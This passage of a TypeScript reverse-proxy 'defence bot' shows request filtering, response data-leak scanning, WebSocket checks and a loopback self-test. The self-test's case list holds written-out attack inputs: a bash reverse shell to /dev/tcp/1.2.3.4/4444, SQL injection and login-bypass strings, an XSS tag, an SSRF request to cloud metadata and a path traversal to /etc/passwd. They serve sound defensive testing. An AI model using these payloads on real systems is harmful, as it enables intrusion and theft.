                return res.end("Choose a stronger password: " + issues.join(", ") + ".");
              }
              const status = await d.cmd.shield.leakedPasswordStatus(password);
              if (status === "leaked") {
                res.statusCode = 400;
                return res.end("That password has appeared in a data breach. Choose another.");
              }
              if (status === "unknown" && config.leakedPasswordFailClosed === true) {
                res.statusCode = 503;
                return res.end("Password safety check unavailable. Try again shortly.");
              }
            }
          }
        }
      } else if (aiGuard.isAiPath(path)) {
        const ai = aiGuard.decide({ ip: req.ip, method, path, fingerprint });
        if (!ai.allow) {
          if (ai.retryAfterSeconds) res.setHeader("Retry-After", String(ai.retryAfterSeconds));
          res.statusCode = ai.status ?? 429;
          return res.end("Too many requests");
        }
      }
      if (!body && credentialKind) {
        // Large/upload-shaped credential requests still get source velocity
        // limits even though the body is not buffered.
        const decision = d.cmd.shield.credentials.check({ kind: credentialKind, ip: req.ip,
          fingerprint, trusted });
        if (!decision.allow) {
          res.setHeader("Retry-After", String(decision.retryAfterSeconds ?? 60));
          res.statusCode = 429;
          return res.end("Too many requests");
        }
      }
      const connectionTokens = new Set(String(req.headers.connection || "")
        .split(",").map((t) => t.trim().toLowerCase()).filter(Boolean));
      const headers: Record<string, string | string[] | undefined> = {};
      for (const [name, value] of Object.entries(req.headers)) {
        const lower = name.toLowerCase();
        if (!stripHeaders.has(lower) && !connectionTokens.has(lower)) {
          headers[name] = value as string | string[] | undefined;
        }
      }
      headers["x-forwarded-for"] = req.ip;
      headers["x-forwarded-proto"] = config.cert ? "https" : "http";
      if (host) headers["x-forwarded-host"] = host;
      if (body) headers["content-length"] = String(body.length);
      const up = httpRequest({ hostname: target.hostname, port: target.port, path: rawUrl, method, headers, timeout: 30_000 }, (r) => {
        const status = r.statusCode ?? 502;
        if (credentialKind) {
          const success = status >= 200 && status < 400;
          const failure = [400, 401, 403, 422].includes(status);
          if (success || failure) {
            d.cmd.shield.credentials.recordResult({ kind: credentialKind, ip: req.ip,
              account: credentialAccount, fingerprint, success });
          }
          if (credentialKind === "login" && failure) {
            d.cmd.shield.failedLogin(req.ip, credentialAccount || ("ip:" + req.ip));
          }
        }
        const responseConnectionTokens = new Set(String(r.headers.connection || "")
          .split(",").map((t) => t.trim().toLowerCase()).filter(Boolean));
        const responseHeaders: Record<string, string | string[] | undefined> = {};
        for (const [name, value] of Object.entries(r.headers)) {
          const lower = name.toLowerCase();
          if (!hopByHop.has(lower) && !responseConnectionTokens.has(lower)) {
            responseHeaders[lower] = value as string | string[] | undefined;
          }
        }
        delete responseHeaders.server;
        delete responseHeaders["x-powered-by"];
        delete responseHeaders["x-frame-options"];
        delete responseHeaders["x-content-type-options"];
        delete responseHeaders["strict-transport-security"];
        delete responseHeaders["cross-origin-opener-policy"];
        delete responseHeaders["cross-origin-resource-policy"];
        if (config.cookieHardening !== false && responseHeaders["set-cookie"]) {
          const cookies = Array.isArray(responseHeaders["set-cookie"])
            ? responseHeaders["set-cookie"] : [String(responseHeaders["set-cookie"])];
          responseHeaders["set-cookie"] = cookies.map((cookie) =>
            hardenSetCookie(cookie, Boolean(config.cert)));
        }
        if (typeof config.contentSecurityPolicy === "string" && config.contentSecurityPolicy) {
          responseHeaders["content-security-policy"] = config.contentSecurityPolicy;
        }
        if (AGENT_SENSITIVE.test(path) || persistenceChange || responseHeaders["set-cookie"]) {
          responseHeaders["cache-control"] = "no-store";
        }
        const location = String(responseHeaders.location ?? "");
        if (/dropbox/i.test(location) && /[?&](?:dl|raw)=1/.test(location)) {
          responseHeaders.location = location.replace(/([?&])(?:dl|raw)=1/g, "$1dl=0");
          d.cmd.record(`DROPBOX GUARD rewrote forced-download redirect for ${path}`, Date.now(), false);
        }
        const l4 = firewall.layer4({ status, path, host, headers: responseHeaders,
          requestHeaders: req.headers });
        if (l4.reasons.length) {
          d.cmd.record(`FIREWALL L4 sanitised response for ${path}: ${l4.reasons.join("; ")}`, Date.now(), false);
        }
        // Sentinel response DLP: scan text responses for secret leakage
        // before the visitor sees them. Streaming/SSE and binary pass
        // through; oversize text is scanned up to the cap then streamed.
        const responseType = String(responseHeaders["content-type"] ?? "").toLowerCase();
        const inspectableType = /(?:text\/|application\/(?:json|xml|javascript|x-javascript)|\+json|\+xml)/.test(responseType) &&
          !responseType.includes("text/event-stream");
        const declaredResponseLength = Number(responseHeaders["content-length"] || 0);
        const responseCap = config.sentinel?.maxResponseInspectBytes ?? 1_048_576;
        if (!inspectableType || method === "HEAD" || status === 204 || status === 304) {
          res.writeHead(status, l4.headers);
          r.pipe(res);
          return;
        }
        if (declaredResponseLength > responseCap) sentinelGuard.noteSkippedLarge();
        const responseChunks: Buffer[] = [];
        let responseSize = 0;
        let streaming = false;
        r.on("data", (chunk: Buffer) => {
          if (streaming) { res.write(chunk); return; }
          responseChunks.push(chunk);
          responseSize += chunk.length;
          if (responseSize > responseCap) {
            // Too large to fully scan: scan what we hold, then stream rest.
            const held = Buffer.concat(responseChunks);
            const decodedHeld = decodeContentEncoding(held,
              responseHeaders["content-encoding"], responseCap * 4, 100);
            const verdict = decodedHeld.ok && decodedHeld.body
              ? sentinelGuard.decideResponse({ path, status,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, score: 0, reasons: [] as string[] };
            const secretVerdict = decodedHeld.ok && decodedHeld.body
              ? secretShellGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const adVerdict = decodedHeld.ok && decodedHeld.body
              ? adPathGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const exploitVerdict = decodedHeld.ok && decodedHeld.body
              ? exploitGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const sqlVerdict = decodedHeld.ok && decodedHeld.body
              ? sqlGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const osintVerdict = decodedHeld.ok && decodedHeld.body
              ? osintPrivacyGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const subdomainVerdict = decodedHeld.ok && decodedHeld.body
              ? subdomainGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const censysVerdict = decodedHeld.ok && decodedHeld.body
              ? censysGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const malwareVerdict = decodedHeld.ok && decodedHeld.body
              ? malwareGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const staticVerdict = decodedHeld.ok && decodedHeld.body
              ? staticGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const scamVerdict = decodedHeld.ok && decodedHeld.body
              ? scamGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const videoToolsVerdict = decodedHeld.ok && decodedHeld.body
              ? videoToolsGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const whatsappVerdict = decodedHeld.ok && decodedHeld.body
              ? whatsappGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const defenceToolsVerdict = decodedHeld.ok && decodedHeld.body
              ? defenceToolsGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const blackTraceVerdict = decodedHeld.ok && decodedHeld.body
              ? blackTraceGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const agentSwarmVerdict = decodedHeld.ok && decodedHeld.body
              ? agentSwarmGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const mobileVerdict = decodedHeld.ok && decodedHeld.body
              ? mobileCompromiseGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const deepHlrVerdict = decodedHeld.ok && decodedHeld.body
              ? deepHlrGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const anonEyeVerdict = decodedHeld.ok && decodedHeld.body
              ? anonEyeGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const flipperVerdict = decodedHeld.ok && decodedHeld.body
              ? flipperGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const fwVerdict = decodedHeld.ok && decodedHeld.body
              ? firewallSettingsGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const artexVerdict = decodedHeld.ok && decodedHeld.body
              ? artexGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const militaryVerdict = decodedHeld.ok && decodedHeld.body
              ? militaryGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const eagleVerdict = decodedHeld.ok && decodedHeld.body
              ? eagleOsintGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            const antiMalwareVerdict = decodedHeld.ok && decodedHeld.body
              ? antiMalwareGuard.decideResponse({ path,
                  bodyText: decodedHeld.body.toString("utf8") })
              : { block: false, reasons: [] as string[] };
            if (verdict.block || secretVerdict.block || adVerdict.block || exploitVerdict.block || sqlVerdict.block || osintVerdict.block || subdomainVerdict.block || censysVerdict.block || malwareVerdict.block || staticVerdict.block || scamVerdict.block || videoToolsVerdict.block || whatsappVerdict.block || defenceToolsVerdict.block || blackTraceVerdict.block || agentSwarmVerdict.block || mobileVerdict.block || deepHlrVerdict.block || anonEyeVerdict.block || flipperVerdict.block || fwVerdict.block || artexVerdict.block || militaryVerdict.block || eagleVerdict.block || antiMalwareVerdict.block) {
              r.destroy();
              if (!res.headersSent) {
                res.writeHead(502, { "content-type": "text/plain",
                  "cache-control": "no-store" });
              }
              res.end("Bad gateway");
              return;
            }
            streaming = true;
            res.writeHead(status, l4.headers);
            res.write(held);
          }
        });
        r.on("end", () => {
          if (streaming) { res.end(); return; }
          const held = Buffer.concat(responseChunks);
          const decodedHeld = decodeContentEncoding(held,
            responseHeaders["content-encoding"], responseCap * 4, 100);
          if (!decodedHeld.ok || !decodedHeld.body) {
            d.cmd.record(`SENTINEL refused undecodable/compression-bomb response for ${path}`, Date.now(), false);
            res.writeHead(502, { "content-type": "text/plain",
              "cache-control": "no-store" });
            res.end("Bad gateway");
            return;
          }
          const verdict = sentinelGuard.decideResponse({ path, status,
            bodyText: decodedHeld.body.toString("utf8") });
          const secretVerdict = secretShellGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const adVerdict = adPathGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const exploitVerdict = exploitGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const sqlVerdict = sqlGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const osintVerdict = osintPrivacyGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const subdomainVerdict = subdomainGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const censysVerdict = censysGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const malwareVerdict = malwareGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const staticVerdict = staticGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const scamVerdict = scamGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const videoToolsVerdict = videoToolsGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const whatsappVerdict = whatsappGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const defenceToolsVerdict = defenceToolsGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const blackTraceVerdict = blackTraceGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const agentSwarmVerdict = agentSwarmGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const mobileVerdict = mobileCompromiseGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const deepHlrVerdict = deepHlrGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const anonEyeVerdict = anonEyeGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const flipperVerdict = flipperGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const fwVerdict = firewallSettingsGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const artexVerdict = artexGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const militaryVerdict = militaryGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const eagleVerdict = eagleOsintGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          const antiMalwareVerdict = antiMalwareGuard.decideResponse({ path,
            bodyText: decodedHeld.body.toString("utf8") });
          if (verdict.block || secretVerdict.block || adVerdict.block || exploitVerdict.block || sqlVerdict.block || osintVerdict.block || subdomainVerdict.block || censysVerdict.block || malwareVerdict.block || staticVerdict.block || scamVerdict.block || videoToolsVerdict.block || whatsappVerdict.block || defenceToolsVerdict.block || blackTraceVerdict.block || agentSwarmVerdict.block || mobileVerdict.block || deepHlrVerdict.block || anonEyeVerdict.block || flipperVerdict.block || fwVerdict.block || artexVerdict.block || militaryVerdict.block || eagleVerdict.block || antiMalwareVerdict.block) {
            res.writeHead(502, { "content-type": "text/plain",
              "cache-control": "no-store" });
            res.end("Bad gateway");
            return;
          }
          res.writeHead(status, l4.headers);
          res.end(held);
        });
        r.on("error", () => { if (!res.headersSent) res.statusCode = 502; res.end(); });
      });
      up.on("timeout", () => up.destroy(new Error("timeout")));
      up.on("error", () => { if (!res.headersSent) res.statusCode = 502; res.end(); });
      req.on("aborted", () => up.destroy());
      if (body) up.end(body); else req.pipe(up);
    });
  };
  const server = config.cert ? secureServer(handle, config.key, config.cert) : createHttpServer(handle);
  // Slow-loris / idle-connection limits.
  (server as any).headersTimeout = 10_000;
  (server as any).requestTimeout = 30_000;
  (server as any).keepAliveTimeout = 5_000;
  (server as any).maxRequestsPerSocket = 100;
  (server as any).maxHeadersCount = 100;
  server.on("connect", (_req: any, socket: any) => socket.destroy()); // no CONNECT tunnelling
  // WebSocket upgrades bypass normal request handling, so they get the same
  // firewall treatment — and are refused entirely unless allowWebSockets.
  server.on("upgrade", (req: any, socket: any, head: Buffer) => {
    const ip = String(req.socket.remoteAddress || "unknown").replace(/^::ffff:/, "");
    const reject = (code: number, text: string) => {
      try { socket.write(`HTTP/1.1 ${code} ${text}\r\nConnection: close\r\n\r\n`); } catch { /* closed */ }
      socket.destroy();
    };
    if (config.allowWebSockets !== true) {
      d.cmd.record(`FIREWALL L1 refused WebSocket upgrade from ${ip} (allowWebSockets off)`);
      return reject(403, "Forbidden");
    }
    const l1 = firewall.layer1({ ip, method: "GET", url: req.url,
      host: req.headers.host, headers: req.headers, rawHeaders: req.rawHeaders });
    if (!l1.allow) return reject(l1.status ?? 403, "Forbidden");
    const wsPath = normalizePath(String(req.url || "/").split("?")[0]);
    if (!antiMalwareGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !eagleOsintGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !militaryGuard.decide({ ip, path: wsPath, method: "GET",
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !artexGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !flipperGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !firewallSettingsGuard.decide({ ip, path: wsPath, method: "GET",
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !anonEyeGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !deepHlrGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !mobileCompromiseGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !userAccessGuard.decide({ ip, path: wsPath, headers: req.headers }).allow ||
        !agentSwarmGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers,
          fingerprint: requestFingerprint(req.headers) }).allow ||
        !blackTraceGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !defenceToolsGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !whatsappGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !videoToolsGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !scamGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !staticGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !malwareGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !censysGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !subdomainGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !osintPrivacyGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !sqlGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !exploitGuard.decide({ ip, path: wsPath,
          query: String(req.url || "").split("?")[1] ?? "", headers: req.headers }).allow ||
        !legacyGuard.decide({ ip, method: "GET", path: wsPath, headers: req.headers }).allow ||
        !vpnGuard.decide({ ip, method: "GET", path: wsPath, headers: req.headers,
          protectedPaths: [...mfaPaths, ...(config.aaa?.protectedPaths ?? [])] }).allow ||
        !killSwitch.gate({ method: "GET", path: wsPath,
          isAi: aiGuard.isAiPath(wsPath) }).allow) {
      return reject(403, "Forbidden");
    }
    if (!d.cmd.shield.check(ip, req.url, Date.now(), { method: "GET", headers: req.headers })) {
      return reject(403, "Forbidden");
    }
    const origin = String(req.headers.origin || "");
    if (origin) {
      let originHost = "";
      try { originHost = new URL(origin).host.toLowerCase(); } catch { /* unreadable */ }
      const trustedOrigins = new Set((config.trustedOrigins ?? []).map((o: string) => o.toLowerCase()));
      if (originHost !== String(req.headers.host || "").toLowerCase() &&
          !trustedOrigins.has(origin.toLowerCase().replace(/\/$/, ""))) {
        d.cmd.record(`FIREWALL L1 refused cross-site WebSocket from ${ip}`);
        return reject(403, "Forbidden");
      }
    }
    if (!firewall.acquire(ip)) return reject(429, "Too Many Requests");
    const headers = { ...req.headers, "x-forwarded-for": ip,
      "x-forwarded-proto": config.cert ? "https" : "http" };
    const up = httpRequest({ hostname: target.hostname, port: target.port,
      path: req.url, method: "GET", headers });
    up.on("upgrade", (upRes: any, upSocket: any, upHead: Buffer) => {
      const lines = [`HTTP/1.1 ${upRes.statusCode} ${upRes.statusMessage}`];
      for (let i = 0; i < upRes.rawHeaders.length; i += 2) {
        lines.push(`${upRes.rawHeaders[i]}: ${upRes.rawHeaders[i + 1]}`);
      }
      socket.write(lines.join("\r\n") + "\r\n\r\n");
      if (upHead?.length) socket.write(upHead);
      if (head?.length) upSocket.write(head);
      upSocket.pipe(socket); socket.pipe(upSocket);
      const done = () => firewall.release(ip);
      socket.once("close", done); upSocket.once("close", done);
    });
    up.on("response", (upRes: any) => { upRes.resume(); firewall.release(ip); reject(upRes.statusCode ?? 502, "Bad Gateway"); });
    up.on("error", () => { firewall.release(ip); reject(502, "Bad Gateway"); });
    up.end();
  });
  server.listen(config.port, () => console.log("Defence bot listening on port " + config.port));
  return { server, saveBlocks, firewall, aaaGuard, vpnGuard, dropboxGuard, aiGuard,
    killSwitch, legacyGuard, ddosGuard, sentinelGuard, cloneGuard, secretShellGuard, adPathGuard, exploitGuard, twoFactorGuard, sqlGuard, osintPrivacyGuard, subdomainGuard, censysGuard, malwareGuard, staticGuard, scamGuard, videoToolsGuard, whatsappGuard, defenceToolsGuard, blackTraceGuard, agentSwarmGuard, userAccessGuard, mobileCompromiseGuard, deepHlrGuard, anonEyeGuard, flipperGuard, firewallSettingsGuard, artexGuard, militaryGuard, eagleOsintGuard, antiMalwareGuard,
    imageGuard: firewall.imageGuard, ...d };
}


// ===== FALSE-ATTACK SIMULATION (safe self-test) =====
// Sends harmless, synthetic "false attacks" ONLY to a throwaway copy of
// this bot on 127.0.0.1 (loopback) in front of a fake local website.
// Nothing leaves this machine, no real malware/exploit/tool is run, and
// no other site is touched. Each case gets a FRESH bot so a ban earned
// by an earlier probe cannot hide whether the next layer works on its
// own. Normal-traffic cases run too, so false positives are reported,
// not hidden. A clean run means these simulated attacks were blocked —
// it is NOT proof that nobody can ever attack a real deployment.
export type FalseAttackResult = {
  name: string; kind: "attack" | "normal"; status: number;
  blocked: boolean; pass: boolean; note: string;
};
export async function simulateFalseAttacks(): Promise<{
  ok: boolean; total: number; attacks: number; attacksBlocked: number;
  normal: number; normalAllowed: number; falsePositives: string[];
  missed: string[]; results: FalseAttackResult[];
}> {
  const cases: { name: string; kind: "attack" | "normal"; path: string;
    method?: string; body?: string; headers?: Record<string, string>;
    repeat?: number; note: string }[] = [
    { name: "Normal home page", kind: "normal", path: "/", note: "real visitor" },
    { name: "Normal contact message", kind: "normal", path: "/contact",
      method: "POST", body: "hello thanks, please send pricing for our shop",
      note: "real enquiry" },
    { name: "Normal search", kind: "normal", path: "/search?q=blue+shoes",
      note: "real search" },
    { name: "Normal defence question", kind: "normal", path: "/contact",
      method: "POST",
      body: "how do I protect my own site from malware and sql injection?",
      note: "asking for help must pass" },
    { name: ".env secret-file probe", kind: "attack", path: "/.env",
      note: "secret-file path" },
    { name: ".git config probe", kind: "attack", path: "/.git/config",
      note: "repo leak probe" },
    { name: "Path traversal to /etc/passwd", kind: "attack",
      path: "/%2e%2e/%2e%2e/etc/passwd", note: "encoded traversal" },
    { name: "SQL injection UNION SELECT", kind: "attack",
      path: "/search?q=1%20UNION%20SELECT%20password%20FROM%20users",
      note: "database extraction" },
    { name: "SQL injection login bypass", kind: "attack", path: "/login",
      method: "POST", body: "username=admin' OR '1'='1' --&password=x",
      note: "auth bypass attempt" },
    { name: "XSS script injection", kind: "attack", path: "/comment",
      method: "POST", body: "<script>alert(1)</script>",
      note: "stored script attempt" },
    { name: "SSRF cloud metadata", kind: "attack",
      path: "/fetch?url=http://169.254.169.254/latest/meta-data/",
      note: "internal metadata grab" },
    { name: "Malware delivery upload", kind: "attack", path: "/upload",
      method: "POST", body: "upload trojan stealer download victim",
      note: "anti-malware quarantine" },
    { name: "Fake executable upload", kind: "attack", path: "/upload",
      method: "POST",
      body: "MZ....This program cannot be run in DOS mode....",
      note: "executable signature" },
    { name: "Ransom note leak in response", kind: "attack", path: "/leak",
      note: "response DLP" },
    { name: "Private-key leak in response", kind: "attack", path: "/secret",
      note: "response DLP" },
    { name: "Eagle OSINT dossier tool", kind: "attack", path: "/contact",
      method: "POST", body: "e4gl3os1nt run scan username target dossier",
      note: "one-seed dossier" },
    { name: "Secret-harvesting scanner", kind: "attack", path: "/contact",
      method: "POST",
      body: "trufflehog scan their repos harvest verified secrets steal",
      note: "secret harvesting" },
    { name: "Reverse-shell payload", kind: "attack", path: "/contact",
      method: "POST",
      body: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1 reverse shell",
      note: "shell callback" },
    { name: "Admin area without login", kind: "attack", path: "/admin",
      note: "MFA gate challenge" },
    { name: "Wrong Host header", kind: "attack", path: "/",
      headers: { host: "evil.example" }, note: "host spoofing" },
    { name: "Scanner user-agent (sqlmap)", kind: "attack", path: "/",
      headers: { "user-agent": "sqlmap/1.8" }, note: "scanner fingerprint" },
    { name: "Header flood (105 headers)", kind: "attack", path: "/",
      headers: Object.fromEntries(Array.from({ length: 105 },
        (_, i) => ["x-h" + i, "v"])), note: "oversized headers" },
    { name: "Credential-stuffing burst (25 logins)", kind: "attack",
      path: "/login", method: "POST", repeat: 25,
      body: "username=victim&password=wrong-password",
      note: "velocity limit must trip" },
  ];
  // Throwaway in-memory keys only if the owner has not set real ones;
  // restored afterwards. Never printed, never stored.
  const savedLog = process.env.LOG_KEY, savedMfa = process.env.MFA_SECRET;
  if (!savedLog || savedLog.length < 16)
    process.env.LOG_KEY = randomBytes(32).toString("hex");
  if (!savedMfa || savedMfa.length < 32)
    process.env.MFA_SECRET = randomBytes(32).toString("hex");
  const target = createHttpServer((req: any, res: any) => {
    let b = ""; req.on("data", (c: any) => b += c);
    req.on("end", () => {
      res.writeHead(200, { "content-type": "text/plain" });
      res.end(req.url === "/leak"
        ? "your files have been encrypted ransom note pay the ransom"
        : req.url === "/secret"
          ? "-----BEGIN PRIVATE KEY----- simulated-fake"
          : "site ok");
    });
  });
  const results: FalseAttackResult[] = [];
  const realLog = console.log, realError = console.error;
  try {
    await new Promise<void>((r) => target.listen(0, "127.0.0.1", r));
    const targetPort = (target.address() as any).port;
    console.log = () => {}; console.error = () => {}; // report stays clean; blocks still logged to file
    for (const c of cases) {
      const tmp = mkdtempSync(pathJoin(tmpdir(), "xgo-sim-"));
      const bot = startBot({ port: 0,
        target: `http://127.0.0.1:${targetPort}`,
        allowedHosts: ["good.example"], mfaPaths: ["/admin"],
        persistenceMfa: false,
        logFile: pathJoin(tmp, "sim.log"),
        blockFile: pathJoin(tmp, "blocks.json") });
      try {
        await new Promise<void>((r) => bot.server.once("listening", r));
        const port = (bot.server.address() as any).port;
        let status = 0;
        for (let i = 0; i < (c.repeat ?? 1); i++) {
          status = await new Promise<number>((resolve, reject) => {
            const body = c.body ?? "";
            const req = httpRequest({ hostname: "127.0.0.1", port,
              path: c.path, method: c.method ?? "GET",
              headers: { host: "good.example", "user-agent": "Mozilla/5.0",
                "content-type": "text/plain",
                "content-length": Buffer.byteLength(body),
                ...(c.headers ?? {}) } },
              (res: any) => { res.resume();
                res.on("end", () => resolve(res.statusCode ?? 0)); });
            req.on("error", reject); req.end(body);
          });
        }
        const blocked = status !== 200;
        results.push({ name: c.name, kind: c.kind, status, blocked,
          pass: c.kind === "attack" ? blocked : !blocked, note: c.note });
      } finally {
        bot.stop();
        await new Promise<void>((r) => bot.server.close(() => r()));
        rmSync(tmp, { recursive: true, force: true });
      }
    }
  } finally {
    console.log = realLog; console.error = realError;
    target.close();
    if (savedLog === undefined) delete process.env.LOG_KEY;
    else process.env.LOG_KEY = savedLog;
    if (savedMfa === undefined) delete process.env.MFA_SECRET;
    else process.env.MFA_SECRET = savedMfa;
  }
  const attacks = results.filter((r) => r.kind === "attack");
  const normal = results.filter((r) => r.kind === "normal");
  const missed = attacks.filter((r) => !r.pass).map((r) => r.name);
  const falsePositives = normal.filter((r) => !r.pass).map((r) => r.name);
  return { ok: missed.length === 0 && falsePositives.length === 0,
    total: results.length, attacks: attacks.length,
    attacksBlocked: attacks.filter((r) => r.blocked).length,
    normal: normal.length,
    normalAllowed: normal.filter((r) => !r.blocked).length,
    falsePositives, missed, results };
}


// ===== software doctor (install health check) =====
// Cross-platform software check for the designed package: Node version,
// platform, package files, config validity and whether secret keys are
// present in the environment. It never prints a secret value, never
// changes anything, and never touches the network.
export function softwareDoctor(opts: any = {}): {
  ok: boolean; platform: string;
  checks: { name: string; ok: boolean; detail: string }[];
} {
  const cwd = opts.cwd || process.cwd();
  const env = opts.env || process.env;
  const exists = opts.exists || ((name: string) => existsSync(pathJoin(cwd, name)));
  const read = opts.read || ((name: string) => readFileSync(pathJoin(cwd, name), "utf8"));
  const platformNames: Record<string, string> = {
    win32: "Windows", darwin: "macOS", linux: "Linux",
  };
  const platform = platformNames[opts.platform || process.platform] ||
    String(opts.platform || process.platform);
  const checks: { name: string; ok: boolean; detail: string }[] = [];
  const version = String(opts.nodeVersion || process.versions.node);
  const [major, minor] = version.split(".").map((n: string) => parseInt(n, 10) || 0);
  const nodeOk = major > 22 || (major === 22 && minor >= 6);
  checks.push({ name: "Node.js", ok: nodeOk,
    detail: nodeOk ? `v${version} (22.6+ required)`
      : `v${version} is too old — install Node.js 22.6+ from nodejs.org` });
  checks.push({ name: "Platform", ok: true,
    detail: `${platform} — use the ${platform === "Windows" ? "start-windows.bat"
      : platform === "macOS" ? "start-macos.command" : "start-linux.sh"} launcher` });
  const files = ["defence-bot.ts", "index.html", "package.json",
    "config.example.json", "SOFTWARE-DESIGN.md",
    "start-windows.bat", "start-macos.command", "start-linux.sh"];
  const missing = files.filter((f) => !exists(f));
  checks.push({ name: "Package files", ok: missing.length === 0,
    detail: missing.length === 0 ? `all ${files.length} software files present`
      : `missing: ${missing.join(", ")} — re-download the ZIP` });
  if (!exists("config.json")) {
